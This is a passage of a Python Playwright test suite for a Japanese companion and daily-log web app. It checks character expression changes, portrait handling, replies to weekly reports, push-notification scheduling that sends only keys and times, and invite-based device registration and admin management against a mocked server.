        self.assertEqual([at("10:59", None, False), at("11:00", task), at("11:05", {"db.tasks": []}), at("11:10")], ["work", "soft", "soft", "work"])
        # 画像のない表情は飛ばして、次に当てはまるもの。どれもなければ通常
        page = self.face_page(faces=["work"], day=10)
        self.assertEqual([at("11:00", task, False), at("21:00", tired, False), at("00:30", {}, False)], ["work", None, None])
        # 日中の過ごし方が「なし」なら、仕事中の顔は出さない
        page = self.face_page(extra={"db.prefs": {"daytime": "none"}}, day=10)
        self.assertIsNone(at("11:00", {}, False))

    def test_face_follows_the_shown_line(self):
        """セリフに表情が決めてあれば、そのセリフが出ている間はその表情。おまかせなら時刻と記録（D-220。本物のセリフ集の割り当てで）"""
        every = ("morning", "work", "worried", "soft", "late", "trouble", "shy")
        def open_home(faces, tone="client"):
            page = self.face_page(faces=faces, extra={"db.prefs": {"tone": tone}}, day=10, hour=11, routes=self.REAL_LINES)
            page.wait_for_function("dialogue !== null && document.getElementById('bubble-text').textContent !== ''", timeout=3_000)
            return page
        say = lambda page, key, index=0, press=True: page.evaluate("([k, i]) => { showLine(k, { index: i }); return Face.update(new Date()); }", [key, index])
        page = open_home(every)
        # おまかせ → 仕事の時間帯なので仕事中。決めてあるセリフ → その表情（10分待たずに、すぐ）。次がおまかせなら戻る
        self.assertEqual([say(page, k) for k in ("touch.hand", "touch.rapid", "touch.hand", "record_done.sleep", "home.after_concern", "home.tasks_all", "touch.day")],
                         ["work", "trouble", "work", "late", "worried", "soft", "work"])
        # 時間がたっても、セリフが出ている間はそのまま
        say(page, "touch.rapid")
        page.clock.fast_forward(20 * 60_000)
        self.assertEqual(page.evaluate("Face.update(new Date())"), "trouble")
        # 「疲れた」のあとでも、褒めるセリフは柔らかい
        page.evaluate("Report.setMoodFor('tired', new Date())")
        self.assertEqual([say(page, "touch.hand"), say(page, "home.tasks_all"), say(page, "touch.hand")], ["worried", "soft", "worried"])
        # 警戒・節目は、仕事中・柔らかいで代わりに出す（D-221）
        self.assertEqual([say(page, "touch.neck"), say(page, "rare.day7")], ["work", "soft"])
        # 関係性・文ごとに違う
        page = open_home(every, "friend")
        self.assertEqual([say(page, "morning_wake.early", i) for i in range(3)], ["worried", "morning", "morning"])
        self.assertEqual([say(page, "hold.hand", i) for i in range(3)], ["trouble", "worried", "work"])
        page = open_home(every, "sweet")
        self.assertEqual([say(page, k) for k in ("touch.rapid", "touch.neck", "touch.return")], ["work", "shy", "soft"])
        self.assertEqual([say(page, "rare.open", i) for i in range(3)], ["soft", "shy", "work"])
        # 画像がないとき：近い表情か通常。時刻と記録の表情で代わりにはしない
        page = open_home(("work", "soft"))
        self.assertEqual([say(page, k) for k in ("touch.hand", "touch.rapid", "touch.neck", "record_done.sleep", "rare.day7")], ["work", None, "work", None, "soft"])
        page = open_home(("work", "soft"), "sweet")
        self.assertEqual(say(page, "touch.neck"), "soft")
        page = open_home(("trouble",))
        self.assertEqual([say(page, "touch.neck"), say(page, "touch.rapid")], [None, "trouble"])  # 警戒を困りでは代わりにしない
        # 記録の返事を取り消したら、前のセリフと表情に戻る
        page = open_home(every)
        say(page, "touch.rapid")
        page.evaluate("pressRecord('sleep')")
        self.assertEqual(page.evaluate("Face.update(new Date())"), "late")
        page.click("#toast button")
        self.assertEqual([page.text_content("#bubble-text"), page.evaluate("Face.update(new Date())")], ["……何だ。", "trouble"])

    def test_face_stays_while_muted_and_returns_after(self):
        """触りすぎて黙っている間は、打ち切りの文の表情のまま。黙る時間（5分）が明けたら、同じ文が出ていても時刻と記録に戻す（D-221）"""
        page = self.face_page(faces=("work", "soft", "trouble"), day=10, hour=11, routes=self.REAL_LINES)
        page.wait_for_function("dialogue !== null && document.getElementById('bubble-text').textContent !== ''", timeout=3_000)
        now = lambda: page.evaluate("Face.update(new Date())")
        page.evaluate("() => { for (let i = 0; i < 12; i++) if (Touch.touch(null, false, Date.now()) === 'touch.stop') return; throw new Error('打ち切りにならない'); }")
        text = page.text_content("#bubble-text")
        real = json.loads((APP_DIR / "data" / "dialogue.json").read_text(encoding="utf-8"))
        self.assertIn(text, next(c for c in real["touch"]["conditions"] if c["id"] == "stop")["lines"])
        self.assertEqual(now(), "trouble")
        # 黙っている間：タスクを終えても、ほかの画面から戻っても、開き直しても、そのまま
        page.evaluate("localStorage.setItem('db.tasks', JSON.stringify([{ id: 'a', title: 'x', done: true, doneAt: Date.now(), createdAt: 1 }]))")
        self.assertEqual(now(), "trouble")
        page.evaluate("location.hash = '#tasks'")
        page.evaluate("location.hash = '#home'")
        page.wait_for_timeout(100)
        self.assertEqual([page.text_content("#bubble-text"), now()], [text, "trouble"])
        page.reload()
        page.wait_for_function("dialogue !== null && document.getElementById('bubble-text').textContent !== ''", timeout=3_000)
        self.assertEqual([page.text_content("#bubble-text"), now()], [text, "trouble"])
        left = page.evaluate("JSON.parse(localStorage.getItem('db.touch')).mutedUntil - Date.now()")
        self.assertTrue(200_000 < left <= 300_000, left)
        at = lambda ms: page.evaluate("(ms) => Face.update(new Date(JSON.parse(localStorage.getItem('db.touch')).mutedUntil + ms))", ms)
        self.assertEqual([at(-1000), at(0)], ["trouble", "soft"])  # 明けたら、今の記録（タスクの完了から30分）で決まる
        page.clock.fast_forward(left + 31_000)  # 画面を開いたままでも、30秒ごとの見直しで戻る
        page.wait_for_timeout(200)
        self.assertEqual([page.text_content("#bubble-text"), page.evaluate("JSON.parse(localStorage.getItem('db.faceNow')).face"), page.evaluate("homeFace.until <= Date.now()")], [text, "soft", True])

    def test_face_opens_with_the_lines_face_without_flash(self):
        """開いたとき、時間帯の顔や通常の画像が一瞬出てから替わらない。触った返事では画像がすぐ替わる（D-220）"""
        page = self.face_page(faces=("work", "worried", "trouble"), colors={"work": (50, 50, 200, 255), "worried": (200, 50, 50, 255), "trouble": (200, 200, 50, 255)},
                              extra={"db.reports": {"2026-11-09": {"mood": "tired", "savedAt": 1}}, "db.records": {"2026-11-10": {"work_start": {"time": "09:00", "at": 1}}}},
                              day=10, hour=9, minute=30, routes=self.REAL_LINES)
        page.add_init_script("window.seen = []; document.addEventListener('DOMContentLoaded', () => new MutationObserver(() => { const s = document.getElementById('portrait-photo').getAttribute('src'); if (s && s !== seen[seen.length - 1]) seen.push(s); }).observe(document.getElementById('portrait-photo'), { attributes: true, attributeFilter: ['src'] }));")
        page.evaluate("Object.keys(localStorage).filter((k) => !['setup.done', 'db.reports', 'db.records'].includes(k)).forEach((k) => localStorage.removeItem(k))")
        page.reload()
        page.wait_for_function("window.seen.length > 0", timeout=5_000)
        page.wait_for_timeout(500)
        tired = next(c for c in json.loads((APP_DIR / "data" / "dialogue.json").read_text(encoding="utf-8"))["home"]["conditions"] if c["id"] == "after_tired")
        self.assertIn(page.text_content("#bubble-text"), tired["lines"])
        self.assertEqual([page.evaluate(self.PIXEL), page.evaluate("seen.length")], [[200, 50, 50], 1])
        # 同じ表情に戻ったときは、読み直さず同じ画像を使う
        page.evaluate("showLine('touch.rapid')")
        page.wait_for_function("seen.length === 2", timeout=3_000)
        self.assertEqual(page.evaluate(self.PIXEL), [200, 200, 50])
        page.evaluate("showLine('home.after_concern')")
        page.wait_for_function("seen.length === 3", timeout=3_000)
        self.assertEqual([page.evaluate(self.PIXEL), page.evaluate("seen[0] === seen[2]")], [[200, 50, 50], True])

    PIXEL = """async () => { const img = document.getElementById('portrait-photo'); await img.decode(); const c = document.createElement('canvas'); c.width = c.height = 1;
      const x = c.getContext('2d'); x.drawImage(img, 0, 0, 1, 1); return [...x.getImageData(0, 0, 1, 1).data].slice(0, 3).map((v) => Math.round(v / 10) * 10); }"""  # 保存（JPEG）での1〜2の差は見ない

    def test_old_face_images_are_not_used(self):
        """表情ごとの画像を選ぶ所はない（D-236）。前の版で入れた画像があっても、写真から選んだ1枚のまま。書き出すファイルにも入れない。初期設定に戻すと、残っていた画像も消える"""
        import base64
        b64 = {k: base64.b64encode(make_png(30, 60, c)).decode() for k, c in (("portrait", (40, 120, 90, 255)), ("face:late", (200, 50, 50, 255)))}
        old = {"db.portrait": self.FACE_BASE, "db.faces": {"late": {"w": 300, "h": 600, "alpha": True, "at": 1}}}
        page = self.clock_page(1, 0, "#home", day=10, init_script="if (!sessionStorage.once) { sessionStorage.once = 1; %s }" % "".join("localStorage.setItem('%s', %s);" % (k, json.dumps(json.dumps(v))) for k, v in old.items()))
        page.evaluate("(all) => Portrait.putAll(Object.fromEntries(Object.entries(all).map(([k, b]) => [k, new Blob([Uint8Array.from(atob(b), (c) => c.charCodeAt(0))], { type: 'image/png' })])))", b64)
        page.reload()  # 1:00。前の版なら「深夜」の画像になる時刻
        page.wait_for_function("document.getElementById('portrait-photo').naturalWidth > 0", timeout=5_000)
        self.assertEqual([page.evaluate(self.PIXEL), page.evaluate("Face.update(new Date())")], [[40, 120, 90], None])
        packed = page.evaluate("Move.pack()")
        self.assertEqual([packed["portrait"][:22], "faces" in packed, "db.faces" in packed["data"]], ["data:image/png;base64,", False, False])
        page.evaluate("location.hash = '#set-kiinichi'")
        self.assertNotIn("表情", page.text_content("#view-set-kiinichi"))
        page.click("#portrait-reset")
        page.click("#confirm-ok")
        page.wait_for_function("localStorage.getItem('db.portrait') === null", timeout=3_000)
        self.assertEqual(page.evaluate("Promise.all([Portrait.getBlob(), Portrait.getBlob('face:late')]).then((l) => [...l.map((b) => b || null), localStorage.getItem('db.faces')])"), [None, None, None])

    def test_face_changes_right_after_mood_and_record(self):
        """ホームで「疲れた」を選んだら、その場で「心配」に。保存した画像が読めなければ通常の画像のまま（D-219）"""
        page = self.face_page(day=10, hour=18, minute=40, colors={"worried": (200, 50, 50, 255), "work": (50, 50, 200, 255), "late": b"broken"},
                              extra={"db.records": {"2026-11-10": {"work_start": {"time": "09:00", "at": 1}}}})
        page.wait_for_function("document.getElementById('portrait-photo').naturalWidth > 0", timeout=5_000)
        self.assertEqual(page.evaluate(self.PIXEL), [50, 50, 200])
        page.click("#record-acts [data-kind=work_end], #record-acts .act:has-text('仕事終わり')")
        page.wait_for_selector("#bubble-mood", state="visible", timeout=3_000)
        page.click("#bubble-mood [data-mood=tired]")
        page.wait_for_timeout(300)
        self.assertEqual([page.evaluate(self.PIXEL), json.loads(page.evaluate("localStorage.getItem('db.faceNow')"))["face"]], [[200, 50, 50], "worried"])
        page.clock.fast_forward(6 * 3600_000)  # 0:40。深夜の画像は壊れている
        page.wait_for_timeout(300)
        self.assertEqual([json.loads(page.evaluate("localStorage.getItem('db.faceNow')"))["face"], page.evaluate(self.PIXEL)], ["late", [40, 120, 90]])

    def test_move_file_with_old_face_images(self):
        """前の版で書き出したファイル（表情ごとの画像入り）も読み込める。写真の1枚だけを使い、この端末に残っていた表情の画像は消す（D-236）"""
        import base64
        png = "data:image/png;base64," + base64.b64encode(make_png(30, 60, (200, 50, 50, 255))).decode()
        page = self.clock_page(10, 0, query="#system", init_script="if (!localStorage.getItem('db.portrait')) { localStorage.setItem('db.portrait', %s); localStorage.setItem('db.faces', '{\"soft\":{}}'); }" % json.dumps(json.dumps(self.FACE_BASE)))
        page.evaluate("(u) => { const b = Uint8Array.from(atob(u.split(',')[1]), (c) => c.charCodeAt(0)); return Portrait.putAll({ 'face:soft': new Blob([b], { type: 'image/png' }) }); }", png)
        old = {"kind": "kiinichi-move", "v": 1, "at": "2026-11-09T10:00:00.000Z", "portrait": png, "faces": {"late": png},
               "data": {"setup.done": "1", "db.portrait": json.dumps(self.FACE_BASE), "db.faces": '{"late":{}}'}}
        page.set_input_files("#move-file", files=[{"name": "m.json", "mimeType": "application/json", "buffer": json.dumps(old).encode()}])
        page.wait_for_selector("#confirm", state="visible")
        with page.expect_navigation():
            page.click("#confirm-ok")
        page.wait_for_function("dialogue !== null", timeout=3_000)
        self.assertEqual(page.evaluate("Promise.all(['portrait', 'face:soft', 'face:late'].map((k) => Portrait.getBlob(k))).then((l) => [...l.map((b) => Boolean(b)), localStorage.getItem('db.faces')])"), [True, False, False, None])

    def test_portrait_transparent_photo_sits_on_bottom(self):
        page = self.portrait_page()
        self.choose_photo(page, make_png(300, 600, (200, 50, 50, 0)))  # 透過の縦長（1:2）
        # 画面に収める：幅 100%・高さ (393/852)/(1/2)=92.3%。足元を画面の下にそろえる
        self.assertIn("width: 100%", self.photo_style(page))
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        conf = json.loads(page.evaluate("localStorage.getItem('db.portrait')"))
        self.assertTrue(conf["alpha"])
        self.assertAlmostEqual(conf["y"], 3.9, delta=0.1)
        box = page.locator("#portrait-photo").bounding_box()
        self.assertAlmostEqual(box["y"] + box["height"], 852, delta=1)
        # 読めないファイルは理由を出す
        page.evaluate("location.hash = '#set-kiinichi'")
        page.set_input_files("#portrait-file", files=[{"name": "x.png", "mimeType": "image/png", "buffer": b"not an image"}])
        page.wait_for_function("document.getElementById('portrait-status').textContent.includes('読み込めませんでした')")

    def test_emblem_behind_photo_stays_while_home_slides_in(self):
        """写真の後ろの紋章は、ほかのタブからホームへ移ったとき、画面が横から入ってくる間も同じ場所にある（D-273）"""
        page = self.portrait_page()
        self.choose_photo(page, make_png(300, 600, (200, 50, 50, 0)))
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        for start in ("tasks", "settings"):
            page.evaluate(f"location.hash = '#{start}'")
            page.wait_for_selector(f"#view-{start}", state="visible")
            page.wait_for_function("document.getAnimations().length === 0")
            left = page.evaluate("""async () => {
              const box = (id) => Math.round(document.getElementById(id).getBoundingClientRect().left * 10) / 10, seen = [], t0 = performance.now();
              location.hash = '#home';
              while (performance.now() - t0 < 600) { await new Promise((r) => requestAnimationFrame(r)); if (!document.getElementById('view-home').hidden) seen.push(box('portrait-emblem')); }
              return { seen: [...new Set(seen)], stage: box('portrait') }; }""")
            self.assertEqual(left["seen"], [left["stage"]], start)

    def test_weekly_reply_once_rewrite_and_sent_next_week(self):
        saved = {"2026-11-09": {"text": "疲れた日が多い週だったな。", "at": 1, "firstSeen": "2026-11-16"}}
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init="localStorage.setItem('db.weekly', %s);" % json.dumps(json.dumps(saved)))
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(calls, [])
        self.assertTrue(page.is_hidden("#weekly-reply-form"))
        self.assertEqual(page.text_content("#weekly-reply-open"), "キィニチにひとこと書く")
        page.click("#weekly-reply-open")
        self.assertTrue(page.is_visible("#weekly-reply-form"))
        self.assertEqual(page.get_attribute("#weekly-reply-input", "maxlength"), "300")
        self.assertEqual(page.text_content("label[for=weekly-reply-input]"), "感想や、書き方の希望などを自由に書いてください。次の週報を書くときの参考にします。")  # D-258
        page.click("#weekly-reply-send")  # 空では送らない
        self.assertIn("ひとことを書いてください", page.text_content("#weekly-reply-status"))
        page.fill("#weekly-reply-input", "もう少し短く書いてほしい")
        page.click("#weekly-reply-send")
        page.wait_for_selector("#weekly-reply-ack", state="visible")
        self.assertEqual(page.text_content("#weekly-reply-ack"), "受け取った。来週のに活かす。")
        self.assertIn("もう少し短く書いてほしい", page.text_content("#weekly-reply-text"))
        stored = json.loads(page.evaluate("localStorage.getItem('db.weekly')"))["2026-11-09"]
        self.assertEqual(stored["reply"]["text"], "もう少し短く書いてほしい")
        self.assertEqual(stored["reply"]["edits"], 0)
        self.assertEqual(stored["text"], "疲れた日が多い週だったな。")  # 作り直さない
        # 1回だけ書き直せる
        self.assertEqual(page.text_content("#weekly-reply-open"), "ひとことを書き直す")
        page.click("#weekly-reply-open")
        self.assertEqual(page.input_value("#weekly-reply-input"), "もう少し短く書いてほしい")
        page.fill("#weekly-reply-input", "短めで、具体的に")
        page.click("#weekly-reply-send")
        page.wait_for_function("document.getElementById('weekly-reply-text').textContent.includes('短めで')")
        self.assertTrue(page.is_hidden("#weekly-reply-open"))
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.weekly')"))["2026-11-09"]["reply"]["edits"], 1)
        page.evaluate("location.hash = '#tasks'")  # 開き直しても、もう書き直せない（初期化で控えが戻るので再読み込みはしない）
        page.evaluate("location.hash = '#summary'")
        self.assertTrue(page.is_hidden("#weekly-reply-open"))
        self.assertIn("短めで、具体的に", page.text_content("#weekly-reply-text"))
        self.assertEqual(len(calls), 0)
        # 次の週：前の週のひとことと返事を一緒に送る
        reports = dict(self.WEEK_REPORTS, **{"2026-11-16": {"mood": "normal", "done": "a", "savedAt": 4}, "2026-11-17": {"mood": "normal", "done": "b", "savedAt": 5},
                                             "2026-11-18": {"mood": "good", "done": "c", "savedAt": 6}})
        weekly = page.evaluate("localStorage.getItem('db.weekly')")
        page2, calls2 = self.weekly_page(reports, day=23, extra_init="localStorage.setItem('db.weekly', %s);" % json.dumps(weekly))
        page2.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(calls2[0]["week"], "2026-11-16")
        self.assertNotIn("previous", calls2[0])
        self.assertIn("<previous_week>\n<headline>疲れた日が多い週だったな。</headline>\n<next>なし</next>\n<aside>なし</aside>\n<reply>短めで、具体的に</reply>\n</previous_week>", calls2[0]["input"])
        self.assertIn("前の週との違い：日報を書いた日 3日→3日、疲れた 2日→0日", calls2[0]["input"])
        self.assertEqual(page2.text_content("#weekly-reply-open"), "キィニチにひとこと書く")  # 新しい週は新しく書ける
        self.assertTrue(page2.is_hidden("#weekly-reply-text"))

    def at_ms(self, day, h, m):
        return int(datetime(2026, 11, day, h, m).timestamp() * 1000)

    def voice_keys(self, calls, path="schedule"):
        return sorted(b["key"] for p, b in calls if p == path)

    NOTICE_FALLBACK = ["時間だ。開いて確かめてくれ。", "知らせることがある。アプリを開いてくれ。", "そろそろだ。中を見ておいてくれ。"]

    def notice(self, page, key):
        """端末の通知の控え（IndexedDB。D-171 ④）。なければ None"""
        return page.evaluate("(k) => Notice.get(k)", key)

    def assert_wire_only(self, sent):
        """送信サーバーに渡したのは、キーと時刻と汎用の一言・キーだけの URL（D-171 ④）"""
        from urllib.parse import quote
        self.assertEqual(set(sent) - {"notBefore"}, {"key", "at", "title", "body", "url"})
        self.assertEqual(sent["title"], "いちにちキィニチ")
        self.assertIn(sent["body"], self.NOTICE_FALLBACK)
        self.assertTrue(sent["url"].endswith("/index.html?source=webpush&k=" + quote(sent["key"], safe="")), sent["url"])

    def test_voice_plan_for_the_rest_of_today(self):
        page, calls = self.voice_page(10, 0)
        self.wait_calls(page, calls, 4)
        sched = {b["key"]: b for p, b in calls if p == "schedule"}
        self.assertEqual(sorted(sched), ["meal:2026-11-09:dinner", "meal:2026-11-09:lunch", "night:2026-11-09", "sleep:2026-11-09"])  # 朝食は過ぎた
        for b in sched.values():
            self.assert_wire_only(b)  # 本文・題名・開く先は送らない（D-171 ④）
        local = {k: self.notice(page, k) for k in sched}  # 本文・題名・開く先は端末の控えに
        self.assertEqual(sched["meal:2026-11-09:lunch"]["at"], self.at_ms(9, 12, 30))
        self.assertEqual(local["meal:2026-11-09:lunch"]["at"], self.at_ms(9, 12, 30))
        self.assertEqual(local["meal:2026-11-09:lunch"]["body"], "そろそろ飯の時間、過ぎてるぞ。食べたら開いて押しておけ。")  # 押すと記録するのは起床だけ（D-256）
        self.assertIn("trigger=midday_check.meal_overdue&line=0", local["meal:2026-11-09:lunch"]["url"])
        self.assertEqual(sched["meal:2026-11-09:dinner"]["at"], self.at_ms(9, 20, 0))
        self.assertEqual(sched["night:2026-11-09"]["at"], self.at_ms(9, 22, 30))
        self.assertEqual(local["night:2026-11-09"]["body"], "結構残ってるな。今日はここまでにするかどうかは、自分で決めろ。")  # 夕食・入浴・歯磨きの3つ
        self.assertEqual(sched["sleep:2026-11-09"]["at"], self.at_ms(9, 23, 30))
        self.assertEqual(local["sleep:2026-11-09"]["title"], "いちにちキィニチ")
        for k, id in (("meal:2026-11-09:lunch", "lunch"), ("sleep:2026-11-09", "sleep")):  # 開くだけの項目（D-256）
            self.assertNotIn("押すと", local[k]["body"])
            self.assertIn(f"&act={id}&day=2026-11-09", local[k]["url"])
            self.assertNotIn("record=", local[k]["url"])
        self.assertEqual(local["night:2026-11-09"]["title"], "いちにちキィニチ")  # 夜の残りの声掛けは開くだけ
        page.reload()  # 変わっていなければ送り直さない
        page.wait_for_function("dialogue !== null")
        page.wait_for_timeout(1200)
        self.assertEqual(len(calls), 4)
        # 前の版で本文ごと予約したもの（控えに w がない）は、キーと時刻だけの形で送り直して置き換える（D-171 ④）
        page.evaluate("localStorage.setItem('db.notify', JSON.stringify(Object.fromEntries(Object.entries(JSON.parse(localStorage.getItem('db.notify'))).map(([k, v]) => [k, { at: v.at, body: v.body }]))))")
        page.evaluate("Voice.sync()")
        self.wait_calls(page, calls, 8)
        self.assertEqual(self.voice_keys(calls[4:]), sorted(sched))
        for p_, b in calls[4:]:
            self.assert_wire_only(b)
        # 控えが見つからず汎用の一言で届いた通知（キーだけの URL）から開くと、ホームを開いて URL からキーを外す
        page.goto(self.base + "index.html?mode=standalone&source=webpush&k=meal%3A2026-11-09%3Alunch")
        page.wait_for_function("dialogue !== null")
        self.assertNotIn("k=", page.url)
        self.assertNotIn("source=webpush", page.url)

    # ---------- 招待制の送信サーバー（D-173） ----------
    DEVICE = {"id": "Dev0123456789abcdefABC", "secret": "S" * 43, "role": "member", "weekly": False}

    def v2_voice_page(self, init="", respond=None):
        """声掛けの予約が動く画面。呼び出しは (送信サーバー, 道, Authorization, 中身) で残す"""
        calls = []
        def handler(route):
            req = route.request
            if req.method == "OPTIONS":
                route.fulfill(status=204, headers=self.CORS)
                return
            host = "v2" if req.url.startswith(self.WORKER) else "other"
            path = req.url.split("/api/", 1)[1]
            body = json.loads(req.post_data) if req.post_data else None
            calls.append((host, path, req.headers.get("authorization"), body))
            status, data = (respond and respond(host, path, body)) or (200, {"ok": True, "subscribed": True, "queue": []})
            if path == "vapid-public-key":
                data = {"publicKey": "BHwerwZnkkro38y8e_YA6eiURgYes1c4BxSzHrU8kWsGJcOF7AvYnH2mievzMzSHhWWTG2DdGjnPDcDXpwrbsYM"}
            if path == "register" and status == 200:
                data = {"ok": True, "id": body["id"], "role": "member", "weekly": True}
            route.fulfill(status=status, content_type="application/json", headers=self.CORS, body=json.dumps(data))
        page = self.routed_timer_page(calls, handler=handler, hour=10, minute=0, voice=True, fake_push=True, device=False)
        if init:
            page.evaluate(init)
        return page, calls

    def wait_for(self, page, cond, timeout=5_000):
        """Python 側の条件がそろうまで、画面の時計を止めずに待つ"""
        for _ in range(timeout // 100):
            if cond():
                return
            page.wait_for_timeout(100)
        self.fail("待っている呼び出しが来ない")

    def test_wrong_admin_key_says_which_is_wrong(self):
        """管理者用の鍵が違うとき（D-179）：招待コードより長い入力なら「管理者用の鍵が一致しません」と言い分ける。
        登録しないまま。招待コードの欄は大文字にしない"""
        bad = {"error": "この招待コードは使えません。入力の間違いか、期限切れか、使用済みです", "code": "bad_invite"}
        page, calls = self.v2_voice_page(respond=lambda h, p, b: (403, bad) if p == "register" else None)
        page.goto(self.base + "index.html?mode=standalone#system")
        page.wait_for_function("dialogue !== null")
        for sel in ("#push-invite", "#setup-invite"):
            self.assertEqual(page.get_attribute(sel, "autocapitalize"), "off")
        page.fill("#push-invite", "0f3c9a2e-1b7d-4c8e-9a61-2d5f7e8b9c10")
        page.click("#push-join-go")
        page.wait_for_function("document.getElementById('push-action').textContent.includes('失敗')", timeout=5_000)
        self.assertIn("管理者用の鍵が一致しません", page.text_content("#push-action"))
        self.assertTrue(page.is_visible("#push-join"))
        self.assertIsNone(page.evaluate("localStorage.getItem('push.device')"))
        # 招待コード（12文字）のときは、送信サーバーの言葉のまま
        page.fill("#push-invite", "K7QM-3WZP-H2RA")
        page.click("#push-join-go")
        page.wait_for_function("document.getElementById('push-action').textContent.includes('この招待コードは使えません')", timeout=5_000)

    def test_register_by_invite_in_settings_schedules_voice(self):
        """未登録の端末（D-171 ⑨・D-185）：声掛けの予約はしない → 通知の設定で招待コード（管理者は管理者用の鍵）を入れて登録すると、
        声掛けを端末の鍵で送信サーバーに入れる"""
        page, calls = self.v2_voice_page()
        sched = lambda: sorted(b["key"] for h, p, a, b in calls if p == "schedule")
        page.wait_for_timeout(800)
        self.assertEqual(sched(), [])
        page.goto(self.base + "index.html?mode=standalone#system")
        page.wait_for_function("dialogue !== null")
        self.assertTrue(page.is_visible("#push-join"))
        self.assertFalse(page.is_visible("#enable-push") or page.is_visible("#push-registered"))
        page.click("#push-join-go")
        self.assertIn("招待コードを入力して", page.text_content("#push-action"))
        page.fill("#push-invite", "admin-token-of-author")
        page.click("#push-join-go")
        page.wait_for_function("document.getElementById('push-action').textContent.includes('有効にしました')", timeout=5_000)
        reg = [b for h, p, a, b in calls if p == "register"][0]
        self.assertEqual(reg["invite"], "admin-token-of-author")
        auth = f"Bearer {reg['id']}.{reg['secret']}"
        self.wait_for(page, lambda: len(sched()) == 4)
        self.assertTrue(all(h == "v2" for h, p, a, b in calls))
        self.assertTrue(all(a == auth for h, p, a, b in calls if p not in ("vapid-public-key", "register")))
        self.assertTrue(page.is_visible("#push-registered") and page.is_visible("#enable-push"))
        self.assertFalse(page.is_visible("#push-join"))

    def test_invite_device_lost_and_unregister(self):
        """送信サーバーに端末が無い（unknown_device）：鍵を忘れ、設定の上に登録し直す案内。
        登録の解除：確かめてから送信サーバーで消し、端末の鍵も忘れる（日報などはそのまま）"""
        dev = json.dumps(json.dumps(self.DEVICE))
        lost = {"on": False}
        page, calls = self.v2_voice_page(respond=lambda h, p, b: (401, {"error": "この端末は登録されていません", "code": "unknown_device"}) if lost["on"] else None)
        page.evaluate(f"localStorage.setItem('push.device', {dev}); localStorage.setItem('db.reports', JSON.stringify({{ '2026-11-09': {{ mood: 'good', savedAt: 1 }} }}))")
        page.goto(self.base + "index.html?mode=standalone#system")
        page.reload()  # 同じ文書の中の移動なので読み直す
        page.wait_for_function("dialogue !== null")
        self.assertTrue(page.is_visible("#push-unregister"))
        page.click("#push-unregister")
        page.wait_for_selector("#confirm", state="visible")
        self.assertIn("登録を解除します", page.text_content("#confirm-text"))
        page.click("#confirm-ok")
        page.wait_for_function("document.getElementById('push-action').textContent.includes('解除しました')", timeout=5_000)
        un = [(h, a) for h, p, a, b in calls if p == "unregister"]
        self.assertEqual(un, [("v2", f"Bearer {self.DEVICE['id']}.{self.DEVICE['secret']}")])
        self.assertIsNone(page.evaluate("localStorage.getItem('push.device')"))
        self.assertIsNotNone(page.evaluate("localStorage.getItem('db.reports')"))
        self.assertTrue(page.is_visible("#push-join"))
        self.assertEqual(page.text_content("#push-device"), "未登録")
        # 登録し直したあと、送信サーバー側で消えていた
        page.evaluate(f"localStorage.setItem('push.device', {dev})")
        lost["on"] = True
        page.goto(self.base + "index.html?mode=standalone#settings")
        page.reload()
        page.wait_for_function("dialogue !== null")
        page.wait_for_function("localStorage.getItem('push.device') === null", timeout=5_000)
        page.wait_for_selector("#push-alert", state="visible", timeout=3_000)
        self.assertIn("招待コードを入力して登録し直して", page.text_content("#push-alert"))
        self.assertEqual(page.get_attribute("body", "data-state"), "ready")  # アプリはそのまま使える

    def test_owner_makes_invites_and_manages_devices(self):
        """開発者向け（D-171 ⑧）：管理者の端末だけに出る。招待コードを作る（週報つきも）。端末の一覧から週報の付け外し・消す"""
        owner = json.dumps(json.dumps({**self.DEVICE, "role": "owner", "weekly": True}))
        devices = {"devices": [
            {"id": self.DEVICE["id"], "role": "owner", "weekly": True, "note": "管理者の鍵で登録", "created_at": 1, "seen_at": 1, "subscribed": True, "queued": 3, "weekly_used": 1, "self": True},
            {"id": "Friend0123456789abcdef", "role": "member", "weekly": False, "note": "Aさん", "created_at": 1, "seen_at": 1, "subscribed": True, "queued": 0, "weekly_used": 0, "self": False}],
            "max": 30, "invites": 1, "weeklyTotal": {"month": "2026-11", "used": 1, "limit": 40}}
        def respond(h, p, b):
            if p == "admin/invite":
                return 200, {"ok": True, "code": "K7QM-3WZP-H2RA", "role": "member", "weekly": b["weekly"], "note": b["note"], "expiresAt": 1763251200000}
            if p == "admin/devices":
                return 200, devices
            return None
        page, calls = self.v2_voice_page(respond=respond)
        page.evaluate(f"localStorage.setItem('push.device', {owner})")
        page.goto(self.base + "index.html?mode=standalone#system")
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertTrue(page.is_visible("#owner-card"))
        page.fill("#invite-note", "Bさん")
        page.click("#invite-make-weekly")
        page.wait_for_selector("#invite-code", state="visible", timeout=3_000)
        self.assertEqual(page.text_content("#invite-code"), "K7QM-3WZP-H2RA")
        self.assertIn("週報つき", page.text_content("#invite-status"))
        inv = [b for h, p, a, b in calls if p == "admin/invite"]
        self.assertEqual(inv, [{"weekly": True, "note": "Bさん"}])
        page.click("#devices-load")
        page.wait_for_selector("#device-list li", timeout=3_000)
        rows = page.eval_on_selector_all("#device-list li p", "els => els.map(e => e.textContent)")
        self.assertTrue(rows[0].startswith("この端末・管理者"))
        self.assertTrue(rows[1].startswith("Aさん・招待・週報なし"))
        self.assertEqual(page.eval_on_selector_all("#device-list li", "els => els.map(e => e.querySelectorAll('button').length)"), [0, 2])  # 自分は消せない
        self.assertIn("端末 2/30 台", page.text_content("#invite-status"))
        page.click("#device-list li:nth-child(2) button:has-text('週報を付ける')")
        self.wait_for(page, lambda: any(p == "admin/device" for h, p, a, b in calls))
        self.assertEqual([b for h, p, a, b in calls if p == "admin/device"][0], {"id": "Friend0123456789abcdef", "action": "weekly", "weekly": True})
        page.click("#device-list li:nth-child(2) button:has-text('消す')")
        page.wait_for_selector("#confirm", state="visible")
        self.assertIn("Aさん", page.text_content("#confirm-text"))
        page.click("#confirm-ok")
        self.wait_for(page, lambda: any(b.get("action") == "remove" for h, p, a, b in calls if p == "admin/device"))

    def test_owner_copies_invite_message_and_sees_send_stats(self):
